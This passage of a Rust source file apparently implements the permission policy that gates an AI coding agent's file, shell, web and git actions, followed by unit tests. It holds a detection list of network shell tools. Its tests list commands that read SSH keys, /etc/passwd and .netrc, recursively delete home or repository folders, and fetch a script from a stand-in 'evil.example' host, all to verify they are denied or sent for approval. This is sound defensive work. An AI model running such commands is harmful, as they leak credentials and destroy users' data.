            action: OrchestrationAction::ManageGoal,
        } => deny("manage_goal is not permitted in read-only Plan mode"),
        ToolInvocation::Tool { .. } => allow("built-in utility tool allowed"),
        ToolInvocation::FileMove { .. } => {
            deny("file move is not permitted in read-only Plan mode")
        }
    }
}

fn evaluate_agent_preset(
    invocation: &ToolInvocation,
    trust_profile: TrustProfile,
) -> PolicyEvaluation {
    match invocation {
        ToolInvocation::File { action, .. } => match action {
            FileAction::Read
            | FileAction::List
            | FileAction::Search
            | FileAction::Write
            | FileAction::Edit => allow("workspace file operation allowed in Agent mode"),
            FileAction::Delete | FileAction::Move => match trust_profile {
                TrustProfile::Strict => ask(
                    format!("file {} requires user approval", action.as_str()),
                    suggest_grant_rule(invocation),
                ),
                TrustProfile::StandardDev | TrustProfile::Trusted => allow(format!(
                    "workspace file {} allowed by trust profile",
                    action.as_str()
                )),
            },
        },
        ToolInvocation::Git { .. } => {
            deny("external git operations are disabled by sandbox policy")
        }
        ToolInvocation::ShellSegment { command, .. } => match trust_profile {
            TrustProfile::Strict => {
                if is_safe_readonly_shell_command(command) || is_safe_build_or_test_command(command)
                {
                    allow("read-only or build/test shell command allowed in Agent mode")
                } else if is_likely_network_shell_command(command) {
                    ask(
                        format!("network shell command `{command}` requires user approval"),
                        suggest_grant_rule(invocation),
                    )
                } else {
                    ask(
                        format!("shell command `{command}` requires user approval"),
                        suggest_grant_rule(invocation),
                    )
                }
            }
            TrustProfile::StandardDev => {
                if is_safe_readonly_shell_command(command)
                    || is_safe_build_or_test_command(command)
                    || is_safe_dev_shell_command(command)
                {
                    allow("local dev shell command allowed by Standard Dev trust profile")
                } else if is_likely_network_shell_command(command) {
                    ask(
                        format!("network shell command `{command}` requires user approval"),
                        suggest_grant_rule(invocation),
                    )
                } else {
                    ask(
                        format!("shell command `{command}` requires user approval"),
                        suggest_grant_rule(invocation),
                    )
                }
            }
            TrustProfile::Trusted => allow("local shell command allowed by Trusted profile"),
        },
        ToolInvocation::Web { action, .. } => match (trust_profile, action) {
            (TrustProfile::Trusted, _) => allow("web access allowed by Trusted profile"),
            (TrustProfile::StandardDev, WebAction::Search) => {
                allow("web search allowed by Standard Dev trust profile")
            }
            _ => ask(
                "outbound web access requires user approval",
                suggest_grant_rule(invocation),
            ),
        },
        ToolInvocation::Mcp { server, tool } => match trust_profile {
            TrustProfile::Trusted => allow(format!(
                "MCP tool `{server}:{tool}` allowed by Trusted profile"
            )),
            TrustProfile::Strict | TrustProfile::StandardDev => ask(
                format!("MCP tool `{server}:{tool}` requires user approval"),
                suggest_grant_rule(invocation),
            ),
        },
        ToolInvocation::Memory { .. } => allow("memory tool allowed in Agent mode"),
        ToolInvocation::Orchestration { .. } => allow("orchestration tool allowed in Agent mode"),
        ToolInvocation::Tool { .. } => allow("built-in utility tool allowed"),
        ToolInvocation::FileMove { .. } => match trust_profile {
            TrustProfile::Strict => ask(
                "file move requires user approval",
                suggest_grant_rule(invocation),
            ),
            TrustProfile::StandardDev | TrustProfile::Trusted => {
                allow("workspace file move allowed by trust profile")
            }
        },
    }
}

fn evaluate_subagent_preset(
    allow_writes: bool,
    owned_files: &[String],
    invocation: &ToolInvocation,
) -> PolicyEvaluation {
    match invocation {
        ToolInvocation::File { action, .. } if action.is_read_only() => {
            allow("read-only file access allowed for subagent")
        }
        ToolInvocation::File {
            action: FileAction::Edit | FileAction::Write,
            path,
        } => {
            if !allow_writes {
                return deny("subagent is read-only");
            }
            let norm = normalize_rel_path_for_match(path);
            let is_owned = owned_files
                .iter()
                .any(|f| normalize_rel_path_for_match(f) == norm);
            if is_owned {
                allow("file is within subagent's owned_target_files")
            } else {
                deny(format!(
                    "path `{norm}` is outside this subagent's owned_target_files"
                ))
            }
        }
        ToolInvocation::Tool { name } if name == "load_skill" || name == "compact_context" => {
            allow("utility tool allowed for subagent")
        }
        _ => deny("operation is not permitted for delegated subagents"),
    }
}

fn allow(reason: impl Into<String>) -> PolicyEvaluation {
    PolicyEvaluation {
        decision: PermissionDecision::Allow,
        matched_rule_id: None,
        reason: reason.into(),
        suggested_rule: None,
    }
}

fn deny(reason: impl Into<String>) -> PolicyEvaluation {
    PolicyEvaluation {
        decision: PermissionDecision::Deny,
        matched_rule_id: None,
        reason: reason.into(),
        suggested_rule: None,
    }
}

fn ask(reason: impl Into<String>, suggested_rule: Option<PermissionMatcher>) -> PolicyEvaluation {
    PolicyEvaluation {
        decision: PermissionDecision::Ask,
        matched_rule_id: None,
        reason: reason.into(),
        suggested_rule,
    }
}

/// Generates a sensible scoped rule suggestion for the UI's "Always allow in workspace" button.
pub fn suggest_grant_rule(invocation: &ToolInvocation) -> Option<PermissionMatcher> {
    match invocation {
        ToolInvocation::File { action, path } => Some(PermissionMatcher::File {
            actions: vec![*action],
            glob: normalize_rel_path_for_match(path),
        }),
        ToolInvocation::FileMove { from_path, .. } => Some(PermissionMatcher::File {
            actions: vec![FileAction::Move],
            glob: normalize_rel_path_for_match(from_path),
        }),
        ToolInvocation::ShellSegment { command, .. } => {
            let tokens: Vec<&str> = command.split_whitespace().collect();
            let pattern = match tokens.as_slice() {
                [] => return None,
                [bin] => (*bin).to_string(),
                [bin, sub, ..] if !sub.starts_with('-') => format!("{bin} {sub} *"),
                [bin, ..] => format!("{bin} *"),
            };
            Some(PermissionMatcher::Shell { pattern })
        }
        ToolInvocation::Git { action, target } => Some(PermissionMatcher::Git {
            actions: vec![*action],
            target_glob: target.clone(),
        }),
        ToolInvocation::Web { action, domain } => Some(PermissionMatcher::Web {
            actions: vec![*action],
            domain_glob: domain.clone(),
        }),
        ToolInvocation::Mcp { server, tool } => Some(PermissionMatcher::Mcp {
            server: server.clone(),
            tool_glob: tool.clone(),
        }),
        ToolInvocation::Memory { action, scope } => Some(PermissionMatcher::Memory {
            actions: vec![*action],
            scope: scope.clone(),
        }),
        ToolInvocation::Orchestration { action } => Some(PermissionMatcher::Orchestration {
            actions: vec![*action],
        }),
        ToolInvocation::Tool { name } => Some(PermissionMatcher::Tool { name: name.clone() }),
    }
}

/// Returns `true` if a single parsed shell command segment is a known read-only inspection command
/// confined to the workspace (no arguments escaping via `/`, `~`, `$HOME`, or `..`).
pub fn is_safe_readonly_shell_command(command: &str) -> bool {
    let tokens: Vec<&str> = command.split_whitespace().collect();
    let Some(first) = tokens.first().copied() else {
        return false;
    };
    let bin = first.rsplit('/').next().unwrap_or(first);
    let rest = &tokens[1..];

    // Reject `find` with mutating flags (`-exec`, `-execdir`, `-delete`, `-ok`) or out-of-workspace roots.
    if bin == "find" {
        if rest
            .iter()
            .any(|t| matches!(*t, "-exec" | "-execdir" | "-delete" | "-ok" | "-okdir"))
        {
            return false;
        }
        return !any_shell_arg_escapes_workspace(rest, false);
    }

    // Reject `sed -i` (in-place mutation) or file arguments escaping the workspace.
    if bin == "sed" {
        if rest
            .iter()
            .any(|t| *t == "-i" || t.starts_with("-i") || *t == "--in-place")
        {
            return false;
        }
        return !sed_or_search_args_escape_workspace(rest, true);
    }

    // Search commands where the first positional argument is a pattern (unless `-e`/`-f` is used).
    if matches!(bin, "rg" | "grep" | "egrep" | "fgrep") {
        return !sed_or_search_args_escape_workspace(rest, false);
    }

    // Read-only file/directory inspection commands whose positional arguments are paths.
    if matches!(
        bin,
        "ls" | "cat"
            | "head"
            | "tail"
            | "wc"
            | "fd"
            | "tree"
            | "stat"
            | "file"
            | "sort"
            | "uniq"
            | "cut"
            | "diff"
    ) {
        return !any_shell_arg_escapes_workspace(rest, false);
    }

    // `jq` takes a filter expression as first positional arg, followed by optional file paths.
    if bin == "jq" {
        return !sed_or_search_args_escape_workspace(rest, false);
    }

    // Pure stdout/metadata utilities that do not read arbitrary filesystem paths.
    if matches!(
        bin,
        "pwd"
            | "which"
            | "whereis"
            | "echo"
            | "printf"
            | "uname"
            | "date"
            | "tr"
            | "true"
            | "false"
    ) {
        return true;
    }

    if matches!(
        bin,
        "cargo" | "rustc" | "node" | "npm" | "python3" | "python" | "go" | "swift" | "dotnet"
    ) {
        if tokens.get(1).copied() == Some("--version") || tokens.get(1).copied() == Some("-V") {
            return true;
        }
        if bin == "cargo" && tokens.get(1).copied() == Some("metadata") {
            return true;
        }
    }

    false
}

/// Checks file path arguments for `rg`/`grep`/`sed`/`jq`, skipping the pattern/filter positional
/// argument while still inspecting `-f`/`--file` values and all subsequent path arguments.
fn sed_or_search_args_escape_workspace(args: &[&str], is_sed: bool) -> bool {
    let mut i = 0;
    let mut saw_explicit_pattern = false;
    let mut skipped_first_positional = false;

    while i < args.len() {
        let arg = args[i];
        if arg == "--" {
            return any_shell_arg_escapes_workspace(&args[i + 1..], false);
        }
        if matches!(arg, "-f" | "--file") {
            saw_explicit_pattern = true;
            if let Some(next) = args.get(i + 1) {
                if shell_arg_escapes_workspace(next, false) {
                    return true;
                }
                i += 2;
                continue;
            }
        }
        if let Some(val) = arg.strip_prefix("--file=") {
            saw_explicit_pattern = true;
            if shell_arg_escapes_workspace(val, false) {
                return true;
            }
            i += 1;
            continue;
        }
        if matches!(arg, "-e" | "--regexp" | "--expression") {
            saw_explicit_pattern = true;
            i += 2;
            continue;
        }
        if arg.starts_with("--regexp=") || arg.starts_with("--expression=") {
            saw_explicit_pattern = true;
            i += 1;
            continue;
        }
        if !is_sed
            && matches!(
                arg,
                "-g" | "--glob" | "-t" | "--type" | "-m" | "-A" | "-B" | "-C"
            )
        {
            i += 2;
            continue;
        }
        if let Some((_, val)) = arg.strip_prefix("--").and_then(|s| s.split_once('=')) {
            if shell_arg_escapes_workspace(val, false) {
                return true;
            }
            i += 1;
            continue;
        }
        if arg.starts_with('-') {
            i += 1;
            continue;
        }
        // First positional argument is the pattern/filter unless `-e`/`-f` was already provided.
        if !saw_explicit_pattern && !skipped_first_positional {
            skipped_first_positional = true;
            i += 1;
            continue;
        }
        if shell_arg_escapes_workspace(arg, false) {
            return true;
        }
        i += 1;
    }
    false
}

/// Returns `true` if a single parsed shell command segment is a standard local build/test/lint command.
pub fn is_safe_build_or_test_command(command: &str) -> bool {
    let tokens: Vec<&str> = command.split_whitespace().collect();
    let Some(first) = tokens.first().copied() else {
        return false;
    };
    let bin = first.rsplit('/').next().unwrap_or(first);
    let sub = tokens.get(1).copied().unwrap_or("");

    match bin {
        "cargo" => matches!(
            sub,
            "test" | "check" | "clippy" | "build" | "fmt" | "doc" | "bench" | "metadata" | "tree"
        ),
        "npm" | "pnpm" | "yarn" | "bun" => {
            matches!(sub, "test" | "run" | "build" | "lint" | "typecheck")
        }
        "npx" => matches!(
            sub,
            "tsc" | "eslint" | "prettier" | "vitest" | "jest" | "vite"
        ),
        "pytest" | "mypy" | "ruff" | "flake8" | "black" => true,
        "python" | "python3" => {
            sub == "-m"
                && matches!(
                    tokens.get(2).copied().unwrap_or(""),
                    "unittest" | "pytest" | "mypy" | "ruff" | "py_compile"
                )
        }
        "go" => matches!(sub, "test" | "vet" | "build" | "fmt"),
        "swift" => matches!(sub, "test" | "build"),
        "dotnet" => matches!(sub, "test" | "build"),
        "gradle" | "gradlew" | "mvn" | "mvnw" => {
            matches!(sub, "test" | "check" | "build" | "verify" | "compile")
        }
        "cmake" | "ctest" | "meson" | "ninja" => true,
        "make" => matches!(sub, "" | "test" | "check" | "build" | "lint" | "all"),
        "mise" => sub == "run",
        _ => false,
    }
}

/// Returns `true` if a single parsed shell command segment is likely to make outbound network
/// requests (HTTP clients, remote shells, package downloads/installs) and should pause for
/// approval unless explicitly allowed.
pub fn is_likely_network_shell_command(command: &str) -> bool {
    let tokens: Vec<&str> = command.split_whitespace().collect();
    let Some(first) = tokens.first().copied() else {
        return false;
    };
    let bin = first.rsplit('/').next().unwrap_or(first);
    let sub = tokens.get(1).copied().unwrap_or("");

    if matches!(
        bin,
        "curl"
            | "wget"
            | "ssh"
            | "scp"
            | "sftp"
            | "rsync"
            | "nc"
            | "ncat"
            | "netcat"
            | "telnet"
            | "ftp"
            | "dig"
            | "nslookup"
            | "host"
            | "ping"
            | "gh"
    ) {
        return true;
    }

    match bin {
        "cargo" => matches!(
            sub,
            "add" | "update" | "fetch" | "install" | "publish" | "search"
        ),
        "npm" | "pnpm" | "yarn" | "bun" => {
            matches!(
                sub,
                "install" | "i" | "ci" | "add" | "update" | "create" | "publish"
            )
        }
        "pip" | "pip3" | "uv" | "poetry" => matches!(sub, "install" | "sync" | "add" | "download"),
        "go" => {
            sub == "get"
                || (sub == "mod"
                    && matches!(tokens.get(2).copied().unwrap_or(""), "download" | "tidy"))
        }
        "mise" => matches!(sub, "install" | "upgrade"),
        "rustup" => matches!(sub, "update" | "install" | "component" | "target"),
        "brew" | "apt" | "apt-get" | "dnf" | "pacman" | "apk" => {
            matches!(sub, "install" | "upgrade" | "update" | "fetch" | "search")
        }
        "docker" | "podman" => matches!(sub, "pull" | "push" | "login"),
        _ => false,
    }
}

/// Returns `true` if a single parsed shell command segment is a common local development
/// command (workspace-confined filesystem manipulation and offline local tool subcommands)
/// auto-allowed under [`TrustProfile::StandardDev`]. Hard Safety checks run before this function,
/// and network-hitting package installs/downloads require approval unless explicitly allowed.
pub fn is_safe_dev_shell_command(command: &str) -> bool {
    let tokens: Vec<&str> = command.split_whitespace().collect();
    let Some(first) = tokens.first().copied() else {
        return false;
    };
    let bin = first.rsplit('/').next().unwrap_or(first);
    let sub = tokens.get(1).copied().unwrap_or("");

    if matches!(bin, "mkdir" | "touch" | "cp" | "mv" | "rm") {
        return !any_shell_arg_escapes_workspace(&tokens[1..], true);
    }

    match bin {
        "cargo" => matches!(sub, "remove" | "run" | "clean"),
        "npm" | "pnpm" | "yarn" | "bun" => matches!(sub, "remove" | "exec"),
        "pip" | "pip3" | "uv" | "poetry" => matches!(sub, "remove" | "run" | "venv"),
        "go" => matches!(sub, "run" | "generate"),
        "mise" => matches!(sub, "use" | "exec"),
        "rustup" => sub == "show",
        _ => false,
    }
}

/// Normalizes a workspace-relative path for glob matching (`./src/a.rs` -> `src/a.rs`).
pub fn normalize_rel_path_for_match(path: &str) -> String {
    let cleaned = path.trim().replace('\\', "/");
    let stripped = cleaned.trim_start_matches("./");
    stripped.trim_end_matches('/').to_string()
}

/// Matches a workspace-relative path against a glob supporting `**`, `*`, and `?`.
pub fn path_glob_matches(pattern: &str, path: &str) -> bool {
    let norm_pat = normalize_rel_path_for_match(pattern);
    let norm_path = normalize_rel_path_for_match(path);
    if norm_pat == "**" || norm_pat == "*" && !norm_path.contains('/') {
        return true;
    }
    let pat_segs: Vec<&str> = if norm_pat.is_empty() {
        vec![]
    } else {
        norm_pat.split('/').collect()
    };
    let path_segs: Vec<&str> = if norm_path.is_empty() {
        vec![]
    } else {
        norm_path.split('/').collect()
    };
    match_path_segments(&pat_segs, &path_segs)
}

fn match_path_segments(pat: &[&str], path: &[&str]) -> bool {
    match (pat.first(), path.first()) {
        (None, None) => true,
        (Some(&"**"), _) => {
            // `**` matches zero segments OR consumes one segment and stays on `**`.
            match_path_segments(&pat[1..], path)
                || (!path.is_empty() && match_path_segments(pat, &path[1..]))
        }
        (Some(p), Some(s)) => wildcard_matches(p, s) && match_path_segments(&pat[1..], &path[1..]),
        _ => false,
    }
}

/// Matches a normalized shell command against a shell pattern.
/// A trailing ` *` matches both the bare prefix (`"cargo test"`) and any space-separated arguments
/// (`"cargo test --workspace"`), without matching `"cargo test_extra"`.
pub fn shell_pattern_matches(pattern: &str, command: &str) -> bool {
    let pat = pattern.trim();
    let cmd = command.trim();
    if pat == "*" || pat == "**" {
        return true;
    }
    if let Some(prefix) = pat.strip_suffix(" *") {
        let prefix = prefix.trim();
        if cmd == prefix {
            return true;
        }
        if let Some(rest) = cmd.strip_prefix(prefix) {
            return rest.starts_with(char::is_whitespace);
        }
        return false;
    }
    wildcard_matches(pat, cmd)
}

/// Simple `*` and `?` wildcard matching (no external regex/glob crate required).
pub fn wildcard_matches(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0usize, 0usize);
    let mut star_pi: Option<usize> = None;
    let mut star_ti: usize = 0;

    while ti < t.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == t[ti]) {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star_pi = Some(pi);
            pi += 1;
            star_ti = ti;
        } else if let Some(sp) = star_pi {
            pi = sp + 1;
            star_ti += 1;
            ti = star_ti;
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn make_rule(
        scope: PermissionScopeLevel,
        matcher: PermissionMatcher,
        decision: PermissionDecision,
    ) -> PermissionRule {
        let now = Utc::now();
        PermissionRule {
            id: Uuid::new_v4(),
            scope,
            workspace_id: None,
            matcher,
            decision,
            description: None,
            created_at: now,
            updated_at: now,
        }
    }

    #[test]
    fn glob_and_shell_pattern_matching_handles_edge_cases() {
        assert!(path_glob_matches("**", "a/b/c.rs"));
        assert!(path_glob_matches("src/**", "src/lib.rs"));
        assert!(path_glob_matches("src/**", "src/nested/deep/mod.rs"));
        assert!(!path_glob_matches("src/**", "tests/lib.rs"));
        assert!(path_glob_matches("**/*.rs", "lib.rs"));
        assert!(path_glob_matches("**/*.rs", "crates/core/src/lib.rs"));
        assert!(!path_glob_matches("src/*.rs", "src/nested/lib.rs"));

        assert!(shell_pattern_matches("cargo test *", "cargo test"));
        assert!(shell_pattern_matches(
            "cargo test *",
            "cargo test --workspace"
        ));
        assert!(!shell_pattern_matches("cargo test *", "cargo test_evil"));
        assert!(shell_pattern_matches(
            "git push origin/*",
            "git push origin/main"
        ));
    }

    #[test]
    fn hard_safety_invariants_cannot_be_overridden_by_allow_rules() {
        let allow_all_shell = make_rule(
            PermissionScopeLevel::Workspace,
            PermissionMatcher::Shell {
                pattern: "*".into(),
            },
            PermissionDecision::Allow,
        );
        let allow_all_files = make_rule(
            PermissionScopeLevel::Workspace,
            PermissionMatcher::File {
                actions: vec![],
                glob: "**".into(),
            },
            PermissionDecision::Allow,
        );
        let policy = PermissionPolicy::from_preset(PolicyPreset::Agent).with_rules(
            vec![],
            vec![allow_all_shell, allow_all_files],
            vec![],
        );

        assert_eq!(
            policy
                .evaluate(&ToolInvocation::ShellSegment {
                    command: "sudo rm -rf /tmp/foo".into(),
                    write_targets: vec![],
                })
                .decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::File {
                    action: FileAction::Write,
                    path: "../outside.txt".into(),
                })
                .decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::File {
                    action: FileAction::Write,
                    path: ".git/config".into(),
                })
                .decision,
            PermissionDecision::Deny
        );
    }

    #[test]
    fn explicit_deny_beats_allow_beats_ask_beats_preset() {
        let deny_secrets = make_rule(
            PermissionScopeLevel::Global,
            PermissionMatcher::File {
                actions: vec![FileAction::Read, FileAction::Write, FileAction::Edit],
                glob: "**/.env*".into(),
            },
            PermissionDecision::Deny,
        );
        let allow_curl_docs = make_rule(
            PermissionScopeLevel::Workspace,
            PermissionMatcher::Shell {
                pattern: "curl https://docs.rs/*".into(),
            },
            PermissionDecision::Allow,
        );
        let policy = PermissionPolicy::from_preset(PolicyPreset::Agent).with_rules(
            vec![deny_secrets],
            vec![allow_curl_docs],
            vec![],
        );

        assert_eq!(
            policy
                .evaluate(&ToolInvocation::File {
                    action: FileAction::Read,
                    path: "apps/api/.env.local".into(),
                })
                .decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::ShellSegment {
                    command: "curl https://docs.rs/serde".into(),
                    write_targets: vec![],
                })
                .decision,
            PermissionDecision::Allow
        );
        // Unmatched curl still resolves to Ask with a suggested grant rule.
        let curl_other = policy.evaluate(&ToolInvocation::ShellSegment {
            command: "curl https://evil.example/install.sh".into(),
            write_targets: vec![],
        });
        assert_eq!(curl_other.decision, PermissionDecision::Ask);
        assert!(curl_other.suggested_rule.is_some());
    }

    #[test]
    fn plan_preset_allows_readonly_shell_and_blocks_mutations() {
        let policy = PermissionPolicy::from_preset(PolicyPreset::Plan);
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::ShellSegment {
                    command: "ls -la".into(),
                    write_targets: vec![],
                })
                .decision,
            PermissionDecision::Allow
        );
        // External git commands are hard-denied across all modes, including Plan.
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::ShellSegment {
                    command: "git status --short".into(),
                    write_targets: vec![],
                })
                .decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::ShellSegment {
                    command: "cargo test".into(),
                    write_targets: vec![],
                })
                .decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::ShellSegment {
                    command: "cat Cargo.toml".into(),
                    write_targets: vec!["out.txt".into()],
                })
                .decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::Memory {
                    action: MemoryAction::Save,
                    scope: Some("workspace".into()),
                })
                .decision,
            PermissionDecision::Allow
        );
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::Memory {
                    action: MemoryAction::Delete,
                    scope: Some("workspace".into()),
                })
                .decision,
            PermissionDecision::Allow
        );
    }

    #[test]
    fn subagent_preset_enforces_owned_files_and_downgrades_ask_to_deny() {
        let policy = PermissionPolicy::from_preset(PolicyPreset::Subagent {
            allow_writes: true,
            owned_files: vec!["src/foo.rs".into()],
        });
        assert!(!policy.interactive);
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::File {
                    action: FileAction::Edit,
                    path: "./src/foo.rs".into(),
                })
                .decision,
            PermissionDecision::Allow
        );
        assert_eq!(
            policy
                .evaluate(&ToolInvocation::File {
                    action: FileAction::Edit,
                    path: "src/bar.rs".into(),
                })
                .decision,
            PermissionDecision::Deny
        );
    }

    #[test]
    fn trust_profiles_control_agent_defaults_without_bypassing_safety_or_rules() {
        let strict = PermissionPolicy::from_preset(PolicyPreset::Agent);
        let standard = PermissionPolicy::from_preset(PolicyPreset::Agent)
            .with_trust_profile(TrustProfile::StandardDev);
        let trusted = PermissionPolicy::from_preset(PolicyPreset::Agent)
            .with_trust_profile(TrustProfile::Trusted);

        let file_del = ToolInvocation::File {
            action: FileAction::Delete,
            path: "src/old.rs".into(),
        };
        let dev_shell = ToolInvocation::ShellSegment {
            command: "mkdir -p tmp/out".into(),
            write_targets: vec![],
        };
        let git_shell_status = ToolInvocation::ShellSegment {
            command: "git status".into(),
            write_targets: vec![],
        };
        let git_shell_commit = ToolInvocation::ShellSegment {
            command: "git commit -m test".into(),
            write_targets: vec![],
        };
        let web_search = ToolInvocation::Web {
            action: WebAction::Search,
            domain: None,
        };
        let web_fetch = ToolInvocation::Web {
            action: WebAction::Fetch,
            domain: Some("docs.rs".into()),
        };
        let mcp = ToolInvocation::Mcp {
            server: "github".into(),
            tool: "list_issues".into(),
        };
        let git_push = ToolInvocation::Git {
            action: GitAction::Push,
            target: Some("origin".into()),
        };
        let sudo_cmd = ToolInvocation::ShellSegment {
            command: "sudo rm -rf /tmp/x".into(),
            write_targets: vec![],
        };

        // Strict
        assert_eq!(strict.evaluate(&file_del).decision, PermissionDecision::Ask);
        assert_eq!(
            strict.evaluate(&dev_shell).decision,
            PermissionDecision::Ask
        );
        assert_eq!(
            strict.evaluate(&web_search).decision,
            PermissionDecision::Ask
        );
        assert_eq!(strict.evaluate(&mcp).decision, PermissionDecision::Ask);

        // StandardDev
        assert_eq!(
            standard.evaluate(&file_del).decision,
            PermissionDecision::Allow
        );
        assert_eq!(
            standard.evaluate(&dev_shell).decision,
            PermissionDecision::Allow
        );
        assert_eq!(
            standard.evaluate(&web_search).decision,
            PermissionDecision::Allow
        );
        assert_eq!(
            standard.evaluate(&web_fetch).decision,
            PermissionDecision::Ask
        );
        assert_eq!(standard.evaluate(&mcp).decision, PermissionDecision::Ask);
        assert_eq!(
            standard.evaluate(&git_push).decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            standard.evaluate(&git_shell_status).decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            standard.evaluate(&git_shell_commit).decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            standard.evaluate(&sudo_cmd).decision,
            PermissionDecision::Deny
        );

        // Trusted
        assert_eq!(
            trusted.evaluate(&file_del).decision,
            PermissionDecision::Allow
        );
        assert_eq!(
            trusted.evaluate(&dev_shell).decision,
            PermissionDecision::Allow
        );
        assert_eq!(
            trusted.evaluate(&web_fetch).decision,
            PermissionDecision::Allow
        );
        assert_eq!(trusted.evaluate(&mcp).decision, PermissionDecision::Allow);
        // External git is hard-denied even in Trusted
        assert_eq!(
            trusted.evaluate(&git_push).decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            trusted.evaluate(&git_shell_status).decision,
            PermissionDecision::Deny
        );
        assert_eq!(
            trusted.evaluate(&git_shell_commit).decision,
            PermissionDecision::Deny
        );
        // Hard safety still denies
        assert_eq!(
            trusted.evaluate(&sudo_cmd).decision,
            PermissionDecision::Deny
        );

        // Plan mode stays read-only even if Trusted profile is set
        let plan_trusted = PermissionPolicy::from_preset(PolicyPreset::Plan)
            .with_trust_profile(TrustProfile::Trusted);
        assert_eq!(
            plan_trusted.evaluate(&file_del).decision,
            PermissionDecision::Deny
        );

        // Explicit Deny rule still overrides Trusted profile
        let trusted_with_deny = trusted.with_rules(
            vec![PermissionRule {
                id: Uuid::new_v4(),
                scope: PermissionScopeLevel::Global,
                workspace_id: None,
                matcher: PermissionMatcher::File {
                    actions: vec![FileAction::Delete],
                    glob: "src/**".into(),
                },
                decision: PermissionDecision::Deny,
                description: Some("Protect src deletes".into()),
                created_at: Utc::now(),
                updated_at: Utc::now(),
            }],
            vec![],
            vec![],
        );
        assert_eq!(
            trusted_with_deny.evaluate(&file_del).decision,
            PermissionDecision::Deny
        );
    }

    #[test]
    fn shell_argument_path_escapes_and_network_commands_are_gated() {
        let plan = PermissionPolicy::from_preset(PolicyPreset::Plan);
        let strict = PermissionPolicy::from_preset(PolicyPreset::Agent);
        let standard = PermissionPolicy::from_preset(PolicyPreset::Agent)
            .with_trust_profile(TrustProfile::StandardDev);

        // Read-only commands targeting outside the workspace must NOT auto-allow.
        for cmd in [
            "cat ~/.ssh/id_rsa",
            "cat /etc/passwd",
            "ls ../sibling",
            "rg secret ~/.aws",
            "rg -f /etc/hosts foo src/",
            "find / -name id_rsa",
            "sed 's/a/b/' /etc/passwd",
            "head -n 5 $HOME/.netrc",
        ] {
            let inv = ToolInvocation::ShellSegment {
                command: cmd.into(),
                write_targets: vec![],
            };
            assert_eq!(
                plan.evaluate(&inv).decision,
                PermissionDecision::Deny,
                "Plan mode must deny `{cmd}`"
            );
            assert_eq!(
                strict.evaluate(&inv).decision,
                PermissionDecision::Ask,
                "Strict mode must ask for `{cmd}`"
            );
            assert_eq!(
                standard.evaluate(&inv).decision,
                PermissionDecision::Ask,
                "StandardDev mode must ask for `{cmd}`"
            );
        }

        // Workspace-confined read-only commands still auto-allow (including patterns with `/`).
        for cmd in [
            "cat src/lib.rs",
            "rg /api/v1 src/",
            "sed /foo/d src/lib.rs",
            "find src -name *.rs",
            "ls -la crates/",
        ] {
            let inv = ToolInvocation::ShellSegment {
                command: cmd.into(),
                write_targets: vec![],
            };
            assert_eq!(
                plan.evaluate(&inv).decision,
                PermissionDecision::Allow,
                "Plan mode should allow workspace-confined `{cmd}`"
            );
        }

        // Recursive `rm` targeting any path outside the workspace is hard-denied.
        for cmd in [
            "rm -rf ~/Documents",
            "rm -rf /Users/alice/Desktop",
            "rm -rf $HOME/projects",
            "rm -rf ../other-repo",
            "rm -rf .git",
        ] {
            let inv = ToolInvocation::ShellSegment {
                command: cmd.into(),
                write_targets: vec![],
            };
            assert_eq!(
                standard.evaluate(&inv).decision,
                PermissionDecision::Deny,
                "Hard safety must deny `{cmd}`"
            );
        }

        // Non-recursive dev file commands escaping workspace escalate to Ask in StandardDev.
        for cmd in [
            "cp src/a.rs /tmp/a.rs",
            "mv src/a.rs ../a.rs",
            "touch .git/x",
        ] {
            let inv = ToolInvocation::ShellSegment {
                command: cmd.into(),
                write_targets: vec![],
            };
            assert_eq!(
                standard.evaluate(&inv).decision,
                PermissionDecision::Ask,
                "StandardDev must ask for `{cmd}`"
            );
        }

        // Network-hitting package installs and HTTP tools must pause and ask unless explicitly allowed.
        for cmd in [
            "curl https://example.com",
            "cargo add serde",
            "cargo fetch",
            "npm install lodash",
            "pip install requests",
            "go get example.com/mod",
            "mise install",
        ] {
            let inv = ToolInvocation::ShellSegment {
                command: cmd.into(),
                write_targets: vec![],
            };
            let eval = standard.evaluate(&inv);
            assert_eq!(
                eval.decision,
                PermissionDecision::Ask,
                "StandardDev must ask for network command `{cmd}`"
            );
            assert!(
                eval.reason.contains("network"),
                "expected network reason for `{cmd}`, got: {}",
                eval.reason
            );
        }

        // Explicit Allow rule still permits a specific network command.
        let allow_cargo_add = make_rule(
            PermissionScopeLevel::Workspace,
            PermissionMatcher::Shell {
                pattern: "cargo add *".into(),
            },
            PermissionDecision::Allow,
        );
        let standard_with_rule = standard.with_rules(vec![], vec![allow_cargo_add], vec![]);
        assert_eq!(
            standard_with_rule
                .evaluate(&ToolInvocation::ShellSegment {
                    command: "cargo add serde".into(),
                    write_targets: vec![],
                })
                .decision,
            PermissionDecision::Allow
        );
    }
}
